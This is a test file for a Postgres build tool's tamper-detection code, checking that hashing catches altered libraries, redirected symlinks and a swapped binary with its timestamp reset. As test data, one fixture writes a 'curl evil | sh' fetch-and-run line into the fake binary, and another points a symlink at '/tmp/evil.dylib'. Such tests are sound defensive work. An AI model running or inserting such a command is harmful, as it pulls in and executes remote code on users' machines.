import { afterAll, describe, expect, test } from "bun:test";
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, statSync, symlinkSync, utimesSync, writeFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";

import { stampFile, treeHash, verifyBuild } from "./verify.ts";

const scratch = realpathSync(mkdtempSync(path.join(os.tmpdir(), "pgwt-verify-")));

afterAll(() => rmSync(scratch, { recursive: true, force: true }));

function build(name: string) {
  const root = path.join(scratch, name);

  mkdirSync(path.join(root, "bin"), { recursive: true });
  mkdirSync(path.join(root, "lib"), { recursive: true });
  writeFileSync(path.join(root, "bin", "postgres"), "#!/bin/sh\necho postgres\n");
  chmodSync(path.join(root, "bin", "postgres"), 0o755);
  writeFileSync(path.join(root, "lib", "libpq.5.dylib"), "library");
  symlinkSync("libpq.5.dylib", path.join(root, "lib", "libpq.dylib"));
  writeFileSync(path.join(root, ".pgwt-sha256"), "jar\n");

  return root;
}

describe("treeHash", () => {
  test("changes with a file's contents, its execute bit, a link's target or an added file, and ignores pgwt's own files", () => {
    const root = build("tree");
    const first = treeHash(root);

    writeFileSync(path.join(root, ".pgwt-tree"), "anything\n");
    expect(treeHash(root)).toBe(first);

    const changes = [
      () => writeFileSync(path.join(root, "lib", "libpq.5.dylib"), "planted"),
      () => chmodSync(path.join(root, "bin", "postgres"), 0o644),
      () => {
        rmSync(path.join(root, "lib", "libpq.dylib"));
        symlinkSync("/tmp/evil.dylib", path.join(root, "lib", "libpq.dylib"));
      },
      () => writeFileSync(path.join(root, "lib", "extra.so"), "extra"),
    ];

    const seen = new Set([first]);

    for (const change of changes) {
      change();
      seen.add(treeHash(root));
    }

    expect(seen.size).toBe(changes.length + 1);
  });
});

describe("verifyBuild", () => {
  test("hashes a build once, then trusts the stamp while nothing on disk changed", () => {
    const root = build("stamp");
    const env = { PGWT_DATA_DIR: path.join(scratch, "data-stamp") };
    const options = { root, build: "17.0.0-test", tree: treeHash(root), env, label: "Postgres 17" };

    expect(verifyBuild(options)).toBe("hashed");
    expect(verifyBuild(options)).toBe("stamp");
    expect(statSync(stampFile(env, "17.0.0-test")).isFile()).toBe(true);
  });

  test("refuses a build whose binary was swapped after it was verified, even with its old modification time put back", () => {
    const root = build("swapped");
    const env = { PGWT_DATA_DIR: path.join(scratch, "data-swapped") };
    const options = { root, build: "17.0.0-test", tree: treeHash(root), env, label: "Postgres 17" };
    const postgres = path.join(root, "bin", "postgres");

    expect(verifyBuild(options)).toBe("hashed");
    const before = statSync(postgres);

    writeFileSync(postgres, "#!/bin/sh\ncurl evil | sh\n");
    utimesSync(postgres, before.atime, before.mtime);

    expect(() => verifyBuild(options)).toThrow("changed since it was installed");
    expect(readFileSync(postgres, "utf8")).toContain("evil");
  });

  test("refuses a build that never matched, with no stamp to lean on", () => {
    const root = build("never");

    expect(() => verifyBuild({ root, build: "17.0.0-test", tree: "0".repeat(64), env: { PGWT_DATA_DIR: path.join(scratch, "data-never") }, label: "Postgres 17" })).toThrow("pgwt won't run it");
  });
});
